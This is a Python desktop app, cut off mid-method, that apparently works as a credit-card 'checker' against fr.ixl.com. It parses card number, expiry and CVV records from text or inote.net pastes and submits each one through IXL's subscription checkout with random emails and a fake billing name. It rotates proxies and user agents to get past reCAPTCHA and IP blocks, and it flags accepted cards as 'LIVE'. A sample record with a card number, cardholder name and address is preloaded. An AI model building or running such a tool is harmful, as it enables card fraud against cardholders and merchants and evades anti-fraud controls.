# f:/new-checklive/ui_matrix.py
"""
Matrix-themed PySide6 desktop UI (zero icons, pure text/monospace).
Target runtime: Python 3.14+ / PySide6 6.12+ (Windows x64).
"""

from __future__ import annotations

import html
import json
import os
import random
import re
import string
import sys
import threading
import time
import urllib.error
import urllib.request
from dataclasses import dataclass
from typing import List

from curl_cffi import requests
from curl_cffi.requests.exceptions import RequestException

from PySide6.QtCore import QRect, Qt, QThread, QTimer, Signal
from PySide6.QtGui import QColor, QFont, QPainter, QPaintEvent
from PySide6.QtWidgets import (
    QApplication,
    QComboBox,
    QFileDialog,
    QFrame,
    QGridLayout,
    QHBoxLayout,
    QHeaderView,
    QLabel,
    QLineEdit,
    QMainWindow,
    QPlainTextEdit,
    QPushButton,
    QSpinBox,
    QSplitter,
    QTableWidget,
    QTableWidgetItem,
    QTabWidget,
    QVBoxLayout,
    QWidget,
)


MATRIX_QSS = """
* {
    font-family: "Consolas", "Cascadia Mono", "Courier New", monospace;
    color: #00ff41;
    selection-background-color: #005f18;
    selection-color: #d8ffd8;
}

QMainWindow, QWidget#RootWidget {
    background-color: #030603;
}

QFrame#Panel {
    background-color: rgba(6, 12, 6, 225);
    border: 1px solid #0f4d1c;
}

QFrame#HeaderBar, QFrame#StatsBar {
    background-color: rgba(4, 9, 4, 235);
    border: 1px solid #136324;
}

QLabel#TitleLabel {
    font-size: 15px;
    font-weight: bold;
    letter-spacing: 1px;
    color: #5cff7a;
}

QLabel#SectionLabel {
    font-size: 11px;
    font-weight: bold;
    letter-spacing: 1px;
    color: #39d353;
    border-bottom: 1px solid #0d3d17;
    padding-bottom: 3px;
}

QLabel#StatValue {
    font-size: 14px;
    font-weight: bold;
    color: #7dff96;
}

QLabel#StatCaption {
    font-size: 10px;
    color: #1f8f36;
}

QLineEdit, QPlainTextEdit, QComboBox, QSpinBox {
    background-color: #020402;
    border: 1px solid #0f4d1c;
    padding: 5px 7px;
    color: #00ff41;
    font-size: 12px;
}

QLineEdit:focus, QPlainTextEdit:focus, QComboBox:focus, QSpinBox:focus {
    border: 1px solid #00ff41;
}

QComboBox::drop-down {
    border-left: 1px solid #0f4d1c;
    width: 18px;
}

QComboBox QAbstractItemView {
    background-color: #030703;
    border: 1px solid #00ff41;
    color: #00ff41;
}

QPushButton {
    background-color: #051408;
    border: 1px solid #167a2c;
    padding: 6px 12px;
    font-size: 12px;
    font-weight: bold;
    color: #39ff64;
}

QPushButton:hover {
    background-color: #0a2b10;
    border: 1px solid #00ff41;
    color: #a8ffb8;
}

QPushButton:pressed {
    background-color: #00ff41;
    color: #020502;
}

QPushButton:disabled {
    background-color: #040904;
    border: 1px solid #0a2910;
    color: #164f21;
}

QPushButton#DangerButton {
    border: 1px solid #6b1d1d;
    color: #ff5c5c;
    background-color: #140505;
}

QPushButton#DangerButton:hover {
    border: 1px solid #ff5c5c;
    background-color: #2b0a0a;
}

QTabWidget::pane {
    border: 1px solid #0f4d1c;
    background-color: rgba(4, 9, 4, 230);
}

QTabBar::tab {
    background-color: #030803;
    border: 1px solid #0f4d1c;
    border-bottom: none;
    padding: 6px 14px;
    margin-right: 2px;
    color: #259c3d;
    font-weight: bold;
    font-size: 11px;
}

QTabBar::tab:selected {
    background-color: #08200d;
    border: 1px solid #00ff41;
    border-bottom: none;
    color: #7dff96;
}

QTableWidget {
    background-color: #020502;
    alternate-background-color: #040b04;
    gridline-color: #0b3314;
    border: none;
    font-size: 12px;
}

QHeaderView::section {
    background-color: #061709;
    color: #4dff73;
    border: 1px solid #0f4d1c;
    padding: 5px;
    font-weight: bold;
    font-size: 11px;
}

QScrollBar:vertical {
    background: #020502;
    width: 10px;
    border: 1px solid #0a3313;
}

QScrollBar::handle:vertical {
    background: #136324;
    min-height: 24px;
}

QScrollBar::handle:vertical:hover {
    background: #00ff41;
}

QScrollBar::add-line:vertical, QScrollBar::sub-line:vertical {
    height: 0px;
}
"""


@dataclass(frozen=True)
class ParsedRecord:
    number: str
    date: str
    cvv: str
    raw: str

    def formatted(self) -> str:
        return f"{self.number}|{self.date}|{self.cvv}"


_RECORD_PATTERN = re.compile(
    r"(?<!\d)(\d{13,19})\s*[|:/;\t,\s]\s*(\d{1,2})\s*[|:/;\t,\s-]\s*(\d{2,4})\s*[|:/;\t,\s]\s*(\d{3,4})(?!\d)"
)


def extract_records(text: str) -> List[ParsedRecord]:
    """Regex-extract (number, MM/YY, cvv) from raw lines or pipe-delimited records."""
    records: List[ParsedRecord] = []
    for line in text.splitlines():
        line_s = line.strip()
        if not line_s:
            continue
        m = _RECORD_PATTERN.search(line_s)
        if not m:
            continue
        number, mm_raw, yy_raw, cvv = m.groups()
        mm_int = int(mm_raw)
        if not (1 <= mm_int <= 12):
            continue
        mm = f"{mm_int:02d}"
        yy = yy_raw[-2:] if len(yy_raw) == 4 else yy_raw.zfill(2)
        records.append(ParsedRecord(number=number, date=f"{mm}/{yy}", cvv=cvv, raw=line_s))
    return records


def fetch_inote_text(url: str, timeout: int = 15) -> str:
    """Fetch note content from https://inote.net/<id> (extracts <textarea> body if HTML)."""
    clean_url = url.strip()
    if not clean_url.startswith(("http://", "https://")):
        clean_url = "https://" + clean_url
    req = urllib.request.Request(
        clean_url,
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Accept": "text/html,text/plain,*/*",
        },
    )
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        body = resp.read().decode("utf-8", errors="replace")
    m = re.search(r"<textarea[^>]*>(.*?)</textarea>", body, re.S | re.I)
    if m:
        return html.unescape(m.group(1)).strip()
    m_pre = re.search(r"<pre[^>]*>(.*?)</pre>", body, re.S | re.I)
    if m_pre:
        return html.unescape(m_pre.group(1)).strip()
    return body.strip()


class InoteFetchWorker(QThread):
    finished_ok = Signal(str, list)
    finished_err = Signal(str)

    def __init__(self, url: str) -> None:
        super().__init__()
        self._url = url

    def run(self) -> None:
        try:
            raw_text = fetch_inote_text(self._url)
            records = extract_records(raw_text)
            self.finished_ok.emit(raw_text, records)
        except Exception as exc:
            self.finished_err.emit(str(exc))


@dataclass(frozen=True)
class ApiEndpointSpec:
    step: str
    method: str
    url: str
    expected: str
    notes: str


API_FLOW_SPECS: List[ApiEndpointSpec] = [
    ApiEndpointSpec(
        "1.1",
        "GET",
        "https://fr.ixl.com/signininfo/api",
        "200 JSON",
        "Edition & sign-in bootstrap",
    ),
    ApiEndpointSpec(
        "1.2",
        "GET",
        "https://fr.ixl.com/ajax/membership/family/subscriptionPrice?childCount=1&paymentPlan=PAY_PER_YEAR",
        "200 JSON",
        "Annual/Monthly pricing lookup",
    ),
    ApiEndpointSpec(
        "2.1",
        "POST",
        "https://www.recaptcha.net/recaptcha/enterprise/reload?k=6LfB_QcrAAAAAH3-44p03SLo8oWwV2VFSvydCVGP",
        "200 Token",
        "reCAPTCHA Enterprise token + /clr",
    ),
    ApiEndpointSpec(
        "2.2",
        "POST",
        "https://fr.ixl.com/ajax/membership/family/checkDuplicateEmail",
        "200 {} | 422",
        "Email uniqueness gate",
    ),
    ApiEndpointSpec(
        "2.4",
        "POST",
        "https://fr.ixl.com/ajax/membership/family/create",
        "200 | 400",
        "Family subscription submit (returns formToken)",
    ),
    ApiEndpointSpec(
        "2.5",
        "POST",
        "https://fr.ixl.com/reporterror/js",
        "200",
        "Client error telemetry on HTTP 400",
    ),
]

_DEFAULT_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)
_RECAPTCHA_SITE_KEY = "6LfB_QcrAAAAAH3-44p03SLo8oWwV2VFSvydCVGP"
_FORM_TOKEN_RE = re.compile(r'formToken["\']?\s*[:=]\s*["\']([0-9a-fA-F]{64})["\']')
_RECAPTCHA_TOKEN_RE = re.compile(r'"rresp","([^"]+)"')


def load_user_agents(filename: str = "user_agents.txt") -> List[str]:
    """Load User-Agent strings from workspace file if present."""
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), filename)
    if not os.path.isfile(path):
        return [_DEFAULT_UA]
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            uas = [ln.strip() for ln in f if ln.strip()]
        return uas if uas else [_DEFAULT_UA]
    except OSError:
        return [_DEFAULT_UA]


def _generate_email() -> str:
    prefix = "".join(random.choices(string.ascii_lowercase, k=8))
    suffix = random.randint(100, 9999)
    return f"{prefix}{suffix}@gmail.com"


def _build_proxies(proxy_str: str) -> dict[str, str] | None:
    clean = proxy_str.strip()
    if not clean:
        return None
    if "://" not in clean:
        clean = f"http://{clean}"
    return {"http": clean, "https": clean}


def parse_proxy_list(proxy_text: str) -> List[str]:
    """Parse comma/newline/semicolon-separated proxy strings."""
    parts = re.split(r"[,;\n\r]+", proxy_text.strip())
    result: List[str] = []
    for p in parts:
        clean = p.strip()
        if not clean:
            continue
        if "://" not in clean:
            clean = f"http://{clean}"
        result.append(clean)
    return result


def load_ocproxy_proxies() -> List[str]:
    """Load enabled proxies from local OCProxyManager db.json (http://127.0.0.1:<port>)."""
    db_path = os.path.join(
        os.path.dirname(os.path.abspath(__file__)),
        "proxy",
        "OCProxyManager-dec",
        "data",
        "db.json",
    )
    if not os.path.isfile(db_path):
        return []
    try:
        with open(db_path, "r", encoding="utf-8", errors="replace") as f:
            data = json.load(f)
        proxies: List[str] = []
        for grp in data.get("groups", []):
            for item in grp.get("proxies", []):
                if not item.get("enabled", True):
                    continue
                port = item.get("local_port") or item.get("port")
                if not port:
                    continue
                user = item.get("auth_user")
                pwd = item.get("auth_pass")
                if user and pwd:
                    proxies.append(f"http://{user}:{pwd}@127.0.0.1:{port}")
                else:
                    proxies.append(f"http://127.0.0.1:{port}")
        return proxies
    except (OSError, ValueError):
        return []


def _fetch_recaptcha_token(session: requests.Session, user_agent: str, timeout: int = 15) -> str:
    """Best-effort request to reCAPTCHA Enterprise reload endpoint."""
    url = f"https://www.recaptcha.net/recaptcha/enterprise/reload?k={_RECAPTCHA_SITE_KEY}"
    try:
        resp = session.post(
            url,
            headers={
                "User-Agent": user_agent,
                "Content-Type": "application/x-protobuf",
            },
            data=b"",
            timeout=timeout,
        )
        m = _RECAPTCHA_TOKEN_RE.search(resp.text)
        if m:
            return m.group(1)
    except RequestException:
        pass
    return ""


def run_ixl_api_flow(
    session: requests.Session,
    base_url: str,
    rec: ParsedRecord,
    plan: str,
    child_count: int,
    user_agent: str,
    form_token_cache: str = "",
    timeout: int = 20,
) -> tuple[str, str, str, str]:
    """
    Execute API.md checkout flow for one regex-parsed record.
    Returns (status_code, detail, category['ok'|'warn'|'err'], next_form_token).
    """
    base = base_url.strip().rstrip("/") or "https://fr.ixl.com"
    headers = {
        "User-Agent": user_agent,
        "Accept": "application/json, text/plain, */*",
        "Origin": base,
        "Referer": f"{base}/notre-offre/famille/abonnement/annuel/maths",
    }

    try:
        # 1.1 Sign-in & Edition bootstrap
        session.get(f"{base}/signininfo/api", headers=headers, timeout=timeout)

        # 1.2 Subscription pricing lookup
        session.get(
            f"{base}/ajax/membership/family/subscriptionPrice",
            params={"childCount": child_count, "paymentPlan": plan},
            headers=headers,
            timeout=timeout,
        )

        # Extract formToken from checkout page if not cached
        form_token = form_token_cache
        if not form_token:
            page_resp = session.get(
                f"{base}/notre-offre/famille/abonnement/annuel/maths",
                headers={**headers, "Accept": "text/html,application/xhtml+xml,*/*"},
                timeout=timeout,
            )
            m_tok = _FORM_TOKEN_RE.search(page_resp.text)
            if m_tok:
                form_token = m_tok.group(1)

        # 2.1 reCAPTCHA Enterprise token
        recaptcha_token = _fetch_recaptcha_token(session, user_agent, timeout=timeout)

        # 2.2 Duplicate email check
        email = _generate_email()
        dup_resp = session.post(
            f"{base}/ajax/membership/family/checkDuplicateEmail",
            headers={**headers, "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
            data={"email": email, "recaptchaToken": recaptcha_token},
            timeout=timeout,
        )
        if dup_resp.status_code == 422:
            return (
                "422",
                "checkDuplicateEmail -> 422 (reCAPTCHA/IP or email gate)",
                "warn",
                form_token,
            )
        if dup_resp.status_code >= 400:
            return (
                f"HTTP {dup_resp.status_code}",
                f"checkDuplicateEmail failed ({dup_resp.status_code})",
                "warn",
                form_token,
            )

        # 2.4 Create family subscription & process payment
        mm_str, yy_str = rec.date.split("/", 1)
        exp_month = int(mm_str)
        exp_year = 2000 + int(yy_str)
        billing_name = "Jean Dupont"

        payload = {
            "model": {
                "email": email,
                "recaptchaToken": recaptcha_token,
                "flowType": "Regular",
                "formToken": form_token,
                "detectedAddress": {"zipCode": "75001", "country": "FR"},
                "paymentMethodDetails": {
                    "paymentType": "CREDIT_CARD",
                    "billingName": billing_name,
                    "address": None,
                    "emailAddress": email,
                    "ipAddress": "",
                    "threeDSAuthenticationDetails": {
                        "additionalShopperDetails": {
                            "javaEnabled": False,
                            "javaScriptEnabled": True,
                            "language": "fr-FR",
                            "colorDepth": 24,
                            "screenHeight": 1080,
                            "screenWidth": 1920,
                            "timeZoneOffset": -60,
                            "userAgent": user_agent,
                            "originUrl": base,
                            "acceptHeader": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                        },
                        "emailAddress": email,
                        "ipAddress": "",
                        "userAgent": user_agent,
                    },
                    "creditCardInfo": {
                        "cardName": billing_name,
                        "cardExpMonth": exp_month,
                        "cardExpYear": exp_year,
                        "cardNumber": rec.number,
                        "securityCode": rec.cvv,
                    },
                },
                "familySubInformation": {
                    "numChildren": child_count,
                    "paymentTerm": plan,
                    "subjectProductElectives": [],
                    "subjectProductOption": "MATH",
                },
                "name": billing_name,
            }
        }

        create_resp = session.post(
            f"{base}/ajax/membership/family/create",
            headers={**headers, "Content-Type": "application/json;charset=UTF-8"},
            json=payload,
            timeout=timeout,
        )

        if create_resp.status_code == 200:
            return ("200 OK", f"LIVE / Subscription OK ({email})", "ok", form_token)

        if create_resp.status_code == 400:
            next_token = form_token
            detail_msg = "HTTP 400"
            try:
                body = create_resp.json()
                if isinstance(body, dict):
                    next_token = body.get("formToken") or form_token
                    action_errs = body.get("actionErrors") or []
                    field_errs = body.get("fieldErrors") or {}
                    if action_errs:
                        detail_msg = str(action_errs[0])
                    elif field_errs:
                        detail_msg = f"fieldErrors: {field_errs}"
            except ValueError:
                detail_msg = create_resp.text[:160].strip() or "HTTP 400"

            # 2.5 Best-effort client error telemetry
            try:
                session.post(
                    f"{base}/reporterror/js",
                    headers={**headers, "Content-Type": "application/json"},
                    json={"error": detail_msg[:200]},
                    timeout=5,
                )
            except RequestException:
                pass

            return ("400", detail_msg, "warn", next_token)

        return (
            f"HTTP {create_resp.status_code}",
            create_resp.text[:160].strip() or f"Unexpected status {create_resp.status_code}",
            "warn" if 400 <= create_resp.status_code < 500 else "err",
            form_token,
        )
    except RequestException as exc:
        return ("NET_ERR", str(exc)[:180], "err", form_token_cache)
    except Exception as exc:
        return ("ERR", str(exc)[:180], "err", form_token_cache)


class ApiCheckWorker(QThread):
    """Runs regex parse -> IXL API flow sequentially off the UI thread."""

    item_processed = Signal(int, str, str, str, str, str, str)
    log_emitted = Signal(str, str)
    batch_finished = Signal(str)

    def __init__(
        self,
        queue: List[str],
        base_url: str,
        plan: str,
        child_count: int,
        proxy_list: List[str],
        delay_ms: int,
        user_agents: List[str],
    ) -> None:
        super().__init__()
        self._queue = queue
        self._base_url = base_url
        self._plan = plan
        self._child_count = child_count
        self._proxy_list = proxy_list
        self._proxy_idx = 0
        self._delay_ms = delay_ms
        self._user_agents = user_agents or [_DEFAULT_UA]
        self._stop_event = threading.Event()
        self._pause_event = threading.Event()

    def pause(self) -> None:
        self._pause_event.set()

    def resume(self) -> None:
        self._pause_event.clear()

    def stop(self) -> None:
        self._stop_event.set()
        self._pause_event.clear()

    def _sleep_responsive(self, ms: int) -> bool:
        """Sleep up to ms milliseconds in 50ms slices; returns False if stopped."""
        remaining = max(0, ms)
        while remaining > 0:
            if self._stop_event.is_set():
                return False
            step = min(50, remaining)
            time.sleep(step / 1000.0)
            remaining -= step
        return not self._stop_event.is_set()

    def _next_proxy(self) -> str:
        if not self._proxy_list:
            return ""
        proxy = self._proxy_list[self._proxy_idx % len(self._proxy_list)]
        self._proxy_idx += 1
        return proxy

    def run(self) -> None:
        form_token_cache = ""
        max_attempts = min(5, len(self._proxy_list)) if self._proxy_list else 1

        for idx, item in enumerate(self._queue, start=1):
            while self._pause_event.is_set() and not self._stop_event.is_set():
                time.sleep(0.05)
            if self._stop_event.is_set():
                self.batch_finished.emit("STOPPED")
                return

            parsed = extract_records(item)
            if not parsed:
                self.item_processed.emit(
                    idx, item, "-", "-", "SKIP", "Regex mismatch (no number/date/cvv)", "warn"
                )
                self.log_emitted.emit("ITEM", f"#{idx} {item} -> SKIP")
            else:
                rec = parsed[0]
                status_code, detail, category = "ERR", "No attempts executed", "err"

                for attempt in range(1, max_attempts + 1):
                    if self._stop_event.is_set():
                        self.batch_finished.emit("STOPPED")
                        return

                    proxy_str = self._next_proxy()
                    session = requests.Session(impersonate="chrome")
                    proxies = _build_proxies(proxy_str)
                    if proxies:
                        session.proxies.update(proxies)
                    ua = random.choice(self._user_agents)

                    self.log_emitted.emit(
                        "PROXY",
                        f"#{idx} attempt {attempt}/{max_attempts} via {proxy_str or 'DIRECT'}",
                    )

                    status_code, detail, category, form_token_cache = run_ixl_api_flow(
                        session=session,
                        base_url=self._base_url,
                        rec=rec,
                        plan=self._plan,
                        child_count=self._child_count,
                        user_agent=ua,
                        form_token_cache=form_token_cache,
                    )

                    if status_code in ("422", "NET_ERR") and attempt < max_attempts:
                        self.log_emitted.emit(
                            "ROTATE",
                            f"#{idx} got {status_code} ({detail}) -> rotating proxy...",
                        )
                        form_token_cache = ""
                        continue
                    break

                self.item_processed.emit(
                    idx, rec.number, rec.date, rec.cvv, status_code, detail, category
                )
                self.log_emitted.emit(
                    "API",
                    f"#{idx} {rec.number} | {rec.date} | {rec.cvv} -> {status_code}: {detail}",
                )

            if idx < len(self._queue) and not self._sleep_responsive(self._delay_ms):
                self.batch_finished.emit("STOPPED")
                return

        self.batch_finished.emit("DONE")


class MatrixRainBackdrop(QWidget):
    """Lightweight animated Matrix character rain rendered behind panels."""

    GLYPHS = "01ABCDEFGHIJKLMNOPQRSTUVWXYZ#$%*+-=<>[]{}"

    def __init__(self, parent: QWidget | None = None) -> None:
        super().__init__(parent)
        self.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents)
        self._enabled = True
        self._col_width = 16
        self._drops: List[int] = []
        self._font = QFont("Consolas", 11)
        self._timer = QTimer(self)
        self._timer.timeout.connect(self._tick)
        self._timer.start(75)

    def set_rain_enabled(self, enabled: bool) -> None:
        self._enabled = enabled
        if enabled:
            self._timer.start(75)
        else:
            self._timer.stop()
        self.update()

    def is_rain_enabled(self) -> bool:
        return self._enabled

    def resizeEvent(self, event) -> None:
        super().resizeEvent(event)
        cols = max(1, self.width() // self._col_width)
        max_rows = max(10, self.height() // 18)
        self._drops = [random.randint(0, max_rows) for _ in range(cols)]

    def _tick(self) -> None:
        if not self._enabled or not self._drops:
            return
        max_rows = max(10, self.height() // 18)
        for i in range(len(self._drops)):
            if self._drops[i] * 18 > self.height() and random.random() > 0.94:
                self._drops[i] = 0
            else:
                self._drops[i] += 1
        self.update()

    def paintEvent(self, event: QPaintEvent) -> None:
        painter = QPainter(self)
        painter.fillRect(self.rect(), QColor(3, 6, 3))
        if not self._enabled:
            return

        painter.setFont(self._font)
        for col_idx, row_idx in enumerate(self._drops):
            x = col_idx * self._col_width
            y = row_idx * 18
            for trail in range(6):
                ty = y - trail * 18
                if ty < 0 or ty > self.height():
                    continue
                alpha = max(12, 95 - trail * 15)
                color = QColor(120, 255, 140, alpha) if trail == 0 else QColor(0, 200, 60, alpha)
                painter.setPen(color)
                ch = random.choice(self.GLYPHS)
                painter.drawText(QRect(x, ty, self._col_width, 18), Qt.AlignmentFlag.AlignCenter, ch)


class MatrixConsoleWindow(QMainWindow):
    """Main Matrix UI window — strictly zero icons."""

    def __init__(self) -> None:
        super().__init__()
        self.setWindowTitle("IXL // MATRIX CONSOLE [NO-ICON]")
        self.resize(1200, 760)
        self.setMinimumSize(940, 600)

        self._running = False
        self._paused = False
        self._queue: List[str] = []
        self._cursor = 0
        self._start_ts = 0.0
        self._count_ok = 0
        self._count_warn = 0
        self._count_err = 0
        self._inote_worker: InoteFetchWorker | None = None
        self._api_worker: ApiCheckWorker | None = None
        self._user_agents = load_user_agents()

        self._clock_timer = QTimer(self)
        self._clock_timer.timeout.connect(self._update_elapsed)

        self._build_ui()
        self.setStyleSheet(MATRIX_QSS)
        self._log("SYSTEM", "Matrix console initialized. Zero-icon mode active.")
        self._log("SPEC", f"Loaded {len(API_FLOW_SPECS)} endpoint specs from API.md profile.")

    def _build_ui(self) -> None:
        root = QWidget(self)
        root.setObjectName("RootWidget")
        self.setCentralWidget(root)

        self._backdrop = MatrixRainBackdrop(root)

        outer = QVBoxLayout(root)
        outer.setContentsMargins(10, 10, 10, 10)
        outer.setSpacing(8)

        # Header bar
        header = QFrame()
        header.setObjectName("HeaderBar")
        header_layout = QHBoxLayout(header)
        header_layout.setContentsMargins(12, 8, 12, 8)

        title = QLabel("FR.IXL.COM // MATRIX WORKBENCH")
        title.setObjectName("TitleLabel")

        self._status_badge = QLabel("[STATE: IDLE]")
        self._status_badge.setStyleSheet("font-weight: bold; color: #39d353;")

        self._rain_btn = QPushButton("RAIN: ON")
        self._rain_btn.setFixedWidth(100)
        self._rain_btn.clicked.connect(self._toggle_rain)

        header_layout.addWidget(title)
        header_layout.addStretch(1)
        header_layout.addWidget(self._status_badge)
        header_layout.addSpacing(12)
        header_layout.addWidget(self._rain_btn)
        outer.addWidget(header)

        # Main splitter
        splitter = QSplitter(Qt.Orientation.Horizontal)
        splitter.setHandleWidth(6)
        outer.addWidget(splitter, 1)

        # Left panel: Inputs & Controls
        left_panel = QFrame()
        left_panel.setObjectName("Panel")
        left_layout = QVBoxLayout(left_panel)
        left_layout.setContentsMargins(10, 10, 10, 10)
        left_layout.setSpacing(8)

        lbl_cfg = QLabel("[01] TARGET & PARAMETERS")
        lbl_cfg.setObjectName("SectionLabel")
        left_layout.addWidget(lbl_cfg)

        grid = QGridLayout()
        grid.setSpacing(6)

        grid.addWidget(QLabel("BASE URL"), 0, 0)
        self._base_url_input = QLineEdit("https://fr.ixl.com")
        grid.addWidget(self._base_url_input, 0, 1)

        grid.addWidget(QLabel("PLAN"), 1, 0)
        self._plan_combo = QComboBox()
        self._plan_combo.addItems(["PAY_PER_YEAR", "PAY_PER_MONTH"])
        grid.addWidget(self._plan_combo, 1, 1)

        grid.addWidget(QLabel("CHILDREN"), 2, 0)
        self._child_spin = QSpinBox()
        self._child_spin.setRange(1, 10)
        self._child_spin.setValue(1)
        grid.addWidget(self._child_spin, 2, 1)

        grid.addWidget(QLabel("PROXY"), 3, 0)
        proxy_row = QHBoxLayout()
        self._proxy_input = QLineEdit()
        self._proxy_input.setPlaceholderText("Auto-sync OCProxy or comma-separated proxies")
        self._sync_proxy_btn = QPushButton("SYNC PROXY")
        self._sync_proxy_btn.setFixedWidth(100)
        self._sync_proxy_btn.clicked.connect(self._sync_ocproxy)
        proxy_row.addWidget(self._proxy_input, 1)
        proxy_row.addWidget(self._sync_proxy_btn)
        grid.addLayout(proxy_row, 3, 1)

        grid.addWidget(QLabel("DELAY MS"), 4, 0)
        self._delay_spin = QSpinBox()
        self._delay_spin.setRange(50, 10000)
        self._delay_spin.setSingleStep(50)
        self._delay_spin.setValue(350)
        grid.addWidget(self._delay_spin, 4, 1)

        left_layout.addLayout(grid)

        lbl_queue = QLabel("[02] INPUT DATA (.TXT / INOTE.NET / REGEX)")
        lbl_queue.setObjectName("SectionLabel")
        left_layout.addWidget(lbl_queue)

        inote_row = QHBoxLayout()
        self._inote_input = QLineEdit()
        self._inote_input.setPlaceholderText("https://inote.net/Nc3mFhDKQW")
        self._inote_btn = QPushButton("FETCH INOTE")
        self._inote_btn.clicked.connect(self._fetch_inote)
        inote_row.addWidget(self._inote_input, 1)
        inote_row.addWidget(self._inote_btn)
        left_layout.addLayout(inote_row)

        self._queue_edit = QPlainTextEdit()
        self._queue_edit.setPlaceholderText(
            "Paste raw lines or load .txt / inote.net...\n"
            "Example: 5239826906975529|01|29|431|Anthony Taylor|..."
        )
        self._queue_edit.setPlainText(
            "5239826906975529|01|29|431|Anthony Taylor|774 Pierce Place|Bloemfontein|ZA|38013|SOUTH AFRICA"
        )
        left_layout.addWidget(self._queue_edit, 1)

        file_row = QHBoxLayout()
        self._load_btn = QPushButton("LOAD .TXT")
        self._load_btn.clicked.connect(self._load_queue_file)
        self._parse_btn = QPushButton("REGEX PARSE")
        self._parse_btn.clicked.connect(self._regex_parse_queue)
        self._clear_btn = QPushButton("CLEAR")
        self._clear_btn.clicked.connect(self._queue_edit.clear)
        file_row.addWidget(self._load_btn)
        file_row.addWidget(self._parse_btn)
        file_row.addWidget(self._clear_btn)
        left_layout.addLayout(file_row)

        lbl_ctrl = QLabel("[03] EXECUTION CONTROL")
        lbl_ctrl.setObjectName("SectionLabel")
        left_layout.addWidget(lbl_ctrl)

        ctrl_row = QHBoxLayout()
        self._start_btn = QPushButton("START")
        self._start_btn.clicked.connect(self._start_run)

        self._pause_btn = QPushButton("PAUSE")
        self._pause_btn.setEnabled(False)
        self._pause_btn.clicked.connect(self._toggle_pause)

        self._stop_btn = QPushButton("STOP")
        self._stop_btn.setObjectName("DangerButton")
        self._stop_btn.setEnabled(False)
        self._stop_btn.clicked.connect(self._stop_run)

        self._export_btn = QPushButton("EXPORT CSV")
        self._export_btn.clicked.connect(self._export_table)

        ctrl_row.addWidget(self._start_btn)
        ctrl_row.addWidget(self._pause_btn)
        ctrl_row.addWidget(self._stop_btn)
        ctrl_row.addWidget(self._export_btn)
        left_layout.addLayout(ctrl_row)

        splitter.addWidget(left_panel)

        # Right panel: Stats + Tabs
        right_panel = QFrame()
        right_panel.setObjectName("Panel")
        right_layout = QVBoxLayout(right_panel)
        right_layout.setContentsMargins(10, 10, 10, 10)
        right_layout.setSpacing(8)

        stats_bar = QFrame()
        stats_bar.setObjectName("StatsBar")
        stats_layout = QHBoxLayout(stats_bar)
        stats_layout.setContentsMargins(10, 6, 10, 6)

        self._stat_total = self._make_stat_block(stats_layout, "QUEUE", "0")
        self._stat_ok = self._make_stat_block(stats_layout, "200 OK", "0")
        self._stat_warn = self._make_stat_block(stats_layout, "400 / 422", "0")
        self._stat_err = self._make_stat_block(stats_layout, "ERR", "0")
        self._stat_time = self._make_stat_block(stats_layout, "ELAPSED", "00:00")
        right_layout.addWidget(stats_bar)

        tabs = QTabWidget()

        # Tab 1: Live Matrix Results
        self._results_table = QTableWidget(0, 6)
        self._results_table.setHorizontalHeaderLabels(
            ["#", "NUMBER", "DATE", "CVV", "STATUS", "DETAIL"]
        )
        self._results_table.setAlternatingRowColors(True)
        self._results_table.setEditTriggers(QTableWidget.EditTrigger.NoEditTriggers)
        self._results_table.verticalHeader().setVisible(False)
        hdr = self._results_table.horizontalHeader()
        hdr.setSectionResizeMode(0, QHeaderView.ResizeMode.ResizeToContents)
        hdr.setSectionResizeMode(1, QHeaderView.ResizeMode.Interactive)
        hdr.setSectionResizeMode(2, QHeaderView.ResizeMode.ResizeToContents)
        hdr.setSectionResizeMode(3, QHeaderView.ResizeMode.ResizeToContents)
        hdr.setSectionResizeMode(4, QHeaderView.ResizeMode.ResizeToContents)
        hdr.setSectionResizeMode(5, QHeaderView.ResizeMode.Stretch)
        tabs.addTab(self._results_table, "LIVE MATRIX")

        # Tab 2: API Flow Spec
        self._spec_table = QTableWidget(len(API_FLOW_SPECS), 5)
        self._spec_table.setHorizontalHeaderLabels(
            ["STEP", "METHOD", "ENDPOINT", "EXPECTED", "NOTES"]
        )
        self._spec_table.setAlternatingRowColors(True)
        self._spec_table.setEditTriggers(QTableWidget.EditTrigger.NoEditTriggers)
        self._spec_table.verticalHeader().setVisible(False)
        for row, spec in enumerate(API_FLOW_SPECS):
            self._spec_table.setItem(row, 0, QTableWidgetItem(spec.step))
            self._spec_table.setItem(row, 1, QTableWidgetItem(spec.method))
            self._spec_table.setItem(row, 2, QTableWidgetItem(spec.url))
            self._spec_table.setItem(row, 3, QTableWidgetItem(spec.expected))
            self._spec_table.setItem(row, 4, QTableWidgetItem(spec.notes))
        shdr = self._spec_table.horizontalHeader()
        shdr.setSectionResizeMode(0, QHeaderView.ResizeMode.ResizeToContents)
        shdr.setSectionResizeMode(1, QHeaderView.ResizeMode.ResizeToContents)
        shdr.setSectionResizeMode(2, QHeaderView.ResizeMode.Stretch)
        shdr.setSectionResizeMode(3, QHeaderView.ResizeMode.ResizeToContents)
        shdr.setSectionResizeMode(4, QHeaderView.ResizeMode.Interactive)
        tabs.addTab(self._spec_table, "API FLOW")

        # Tab 3: Raw Console Log
        self._log_view = QPlainTextEdit()
        self._log_view.setReadOnly(True)
        tabs.addTab(self._log_view, "RAW LOG")

        right_layout.addWidget(tabs, 1)
        splitter.addWidget(right_panel)
        splitter.setSizes([380, 800])

    def _make_stat_block(self, parent_layout: QHBoxLayout, caption: str, initial: str) -> QLabel:
        box = QVBoxLayout()
        box.setSpacing(1)
        cap_lbl = QLabel(caption)
        cap_lbl.setObjectName("StatCaption")
        val_lbl = QLabel(initial)
        val_lbl.setObjectName("StatValue")
        box.addWidget(cap_lbl)
        box.addWidget(val_lbl)
        parent_layout.addLayout(box)
        parent_layout.addStretch(1)
        return val_lbl

    def resizeEvent(self, event) -> None:
        super().resizeEvent(event)
        if hasattr(self, "_backdrop") and self.centralWidget():
